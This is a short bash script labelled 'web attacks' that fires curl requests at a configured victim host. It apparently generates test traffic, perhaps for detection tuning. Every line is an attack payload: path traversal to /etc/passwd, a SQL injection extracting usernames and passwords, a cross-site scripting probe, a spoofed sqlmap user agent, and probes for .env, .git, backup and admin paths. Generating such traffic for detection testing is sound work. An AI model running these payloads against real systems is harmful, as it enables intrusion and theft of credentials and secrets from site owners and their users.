#!/usr/bin/env bash
#web attacks
source /attacks/00-config.sh
URL="http://$VICTIM"
set -x
curl -s -o /dev/null --path-as-is "$URL/../../../../etc/passwd"
curl -s -o /dev/null "$URL/products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users"
curl -s -o /dev/null "$URL/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
curl -s -o /dev/null -A "sqlmap/1.8#stable (https://sqlmap.org)" "$URL/login.php?user=admin"
for p in admin backup .git .env wp-login.php phpmyadmin config.php; do
  curl -s -o /dev/null "$URL/$p"
done
